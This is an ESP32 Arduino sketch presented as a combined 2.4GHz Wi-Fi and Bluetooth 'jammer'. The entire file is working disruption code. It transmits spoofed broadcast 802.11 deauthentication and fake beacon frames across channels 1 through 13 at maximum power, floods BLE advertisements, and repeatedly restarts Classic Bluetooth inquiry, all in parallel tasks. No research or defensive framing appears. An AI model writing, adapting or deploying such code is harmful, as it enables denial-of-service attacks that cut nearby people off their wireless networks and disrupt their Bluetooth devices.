// ============================================================
// ESP32 Combined 2.4GHz Wi-Fi + BLE + Classic BT Speaker Disruptor
// Target: ESP-WROOM-32
// File: sketch/sketch.ino
// Requires: ESP32 Arduino Core v2.0.x or v3.x
// ============================================================

#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_coexist.h>
#include "BLEDevice.h"
#include "BLEServer.h"
#include "BLEAdvertising.h"
#include "BluetoothSerial.h"
#include "esp_bt.h"
#include "esp_bt_main.h"
#include "esp_gap_bt_api.h"

BluetoothSerial SerialBT;
BLEServer* pServer = nullptr;
BLEAdvertising* pAdvertising = nullptr;

// Broadcast MAC for Wi-Fi deauth / disassoc frames
const uint8_t broadcastMac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

// ------------------------------------------------------------
// Generate random MAC
// ------------------------------------------------------------
void generateRandomMAC(uint8_t* mac) {
  for (int i = 0; i < 6; i++) {
    mac[i] = esp_random() & 0xFF;
  }
  mac[0] |= 0x02; // Locally administered bit
  mac[0] &= 0xFE; // Unicast
}

// ------------------------------------------------------------
// Build 802.11 Deauth frame (26 bytes)
// ------------------------------------------------------------
int buildDeauthFrame(uint8_t* frame, const uint8_t* dest, const uint8_t* src, const uint8_t* bssid) {
  frame[0] = 0xC0; // Type/Subtype: Deauthentication
  frame[1] = 0x00;
  frame[2] = 0x00; // Duration
  frame[3] = 0x00;
  memcpy(&frame[4], dest, 6);
  memcpy(&frame[10], src, 6);
  memcpy(&frame[16], bssid, 6);
  frame[22] = 0x00; // Seq control
  frame[23] = 0x00;
  frame[24] = 0x07; // Reason: Class 3 frame received from nonassociated station
  frame[25] = 0x00;
  return 26;
}

// ------------------------------------------------------------
// Build 802.11 Beacon frame (spoofed, 60 bytes)
// ------------------------------------------------------------
int buildBeaconFrame(uint8_t* frame, const uint8_t* bssid, uint8_t channel) {
  memset(frame, 0, 60);
  frame[0] = 0x80; // Beacon
  frame[1] = 0x00;
  frame[2] = 0x00;
  frame[3] = 0x00;
  memcpy(&frame[4], broadcastMac, 6); // Dest
  memcpy(&frame[10], bssid, 6);       // Src
  memcpy(&frame[16], bssid, 6);       // BSSID
  frame[22] = 0x00;
  frame[23] = 0x00;
  // Fixed parameters (timestamp 8 bytes + beacon interval 2 + cap 2)
  frame[24] = 0x00; // Timestamp (zeroed)
  frame[32] = 0x64; // Beacon interval 100ms
  frame[33] = 0x00;
  frame[34] = 0x01; // Capability: ESS
  frame[35] = 0x00;
  // SSID IE
  frame[36] = 0x00; // SSID tag
  frame[37] = 0x04; // length
  frame[38] = 'J';
  frame[39] = 'A';
  frame[40] = 'M';
  frame[41] = '!';
  // Supported rates IE
  frame[42] = 0x01;
  frame[43] = 0x01;
  frame[44] = 0x82;
  // DS Parameter IE (channel)
  frame[45] = 0x03;
  frame[46] = 0x01;
  frame[47] = channel;
  return 48;
}

// ------------------------------------------------------------
// Task 1: Wi-Fi 2.4GHz Deauth + Beacon Flood (Core 0)
// ------------------------------------------------------------
void wifiFloodTask(void* parameter) {
  uint8_t deauthFrame[26];
  uint8_t beaconFrame[60];
  uint8_t srcMac[6];
  uint8_t bssid[6];

  while (true) {
    for (uint8_t ch = 1; ch <= 13; ch++) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      delay(1);

      for (int i = 0; i < 6; i++) {
        generateRandomMAC(srcMac);
        generateRandomMAC(bssid);
      }

      // Send spoofed beacons
      buildBeaconFrame(beaconFrame, bssid, ch);
      for (int i = 0; i < 15; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, beaconFrame, 48, false);
      }

      // Send broadcast deauth
      buildDeauthFrame(deauthFrame, broadcastMac, srcMac, bssid);
      for (int i = 0; i < 10; i++) {
        esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, 26, false);
      }
    }
  }
}

// ------------------------------------------------------------
// Task 2: BLE Advertising Flood (Core 1)
// ------------------------------------------------------------
void bleFloodTask(void* parameter) {
  BLEAdvertisementData advData;
  BLEAdvertisementData scanData;

  while (true) {
    uint8_t mac[6];
    generateRandomMAC(mac);

    advData.clear();
    advData.setFlags(0x06);
    advData.setName("JAM");
    advData.setManufacturerData(String((char*)mac, 6));

    scanData.clear();
    scanData.setName("JAMMER");

    pAdvertising->setAdvertisementData(advData);
    pAdvertising->setScanResponseData(scanData);
    pAdvertising->start();
    delay(2);
    pAdvertising->stop();
  }
}

// ------------------------------------------------------------
// Task 3: Classic Bluetooth Inquiry Flood (Core 1)
// ------------------------------------------------------------
void btClassicFloodTask(void* parameter) {
  esp_bt_gap_start_discovery(ESP_BT_INQ_MODE_GENERAL_INQUIRY, 10, 0);

  while (true) {
    esp_bt_gap_cancel_discovery();
    delay(1);
    esp_bt_gap_start_discovery(ESP_BT_INQ_MODE_GENERAL_INQUIRY, 10, 0);
    delay(5);
  }
}

// ------------------------------------------------------------
// Setup
// ------------------------------------------------------------
void setup() {
  Serial.begin(115200);
  delay(1000);
  Serial.println("Combined 2.4GHz Jammer starting...");

  // Init Wi-Fi in STA mode for raw 802.11 TX
  WiFi.mode(WIFI_MODE_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_max_tx_power(80); // 20 dBm
  esp_wifi_set_ps(WIFI_PS_NONE);

  // Coexistence balance between Wi-Fi and BT
  esp_coex_preference_set(ESP_COEX_PREFER_BALANCE);

  // Init Classic BT
  SerialBT.begin("ESP32_JAM");

  // Init BLE
  BLEDevice::init("JAMMER");
  pServer = BLEDevice::createServer();
  pAdvertising = BLEDevice::getAdvertising();
  pAdvertising->setMinInterval(0x20);
  pAdvertising->setMaxInterval(0x20);

  // Pin Wi-Fi flood to Core 0, BT/BLE flood to Core 1
  xTaskCreatePinnedToCore(wifiFloodTask, "WiFiFlood", 4096, NULL, 12, NULL, 0);
  xTaskCreatePinnedToCore(bleFloodTask, "BLEFlood", 4096, NULL, 10, NULL, 1);
  xTaskCreatePinnedToCore(btClassicFloodTask, "BTClassic", 4096, NULL, 10, NULL, 1);

  Serial.println("Jammer active.");
}

void loop() {
  delay(1000);
}
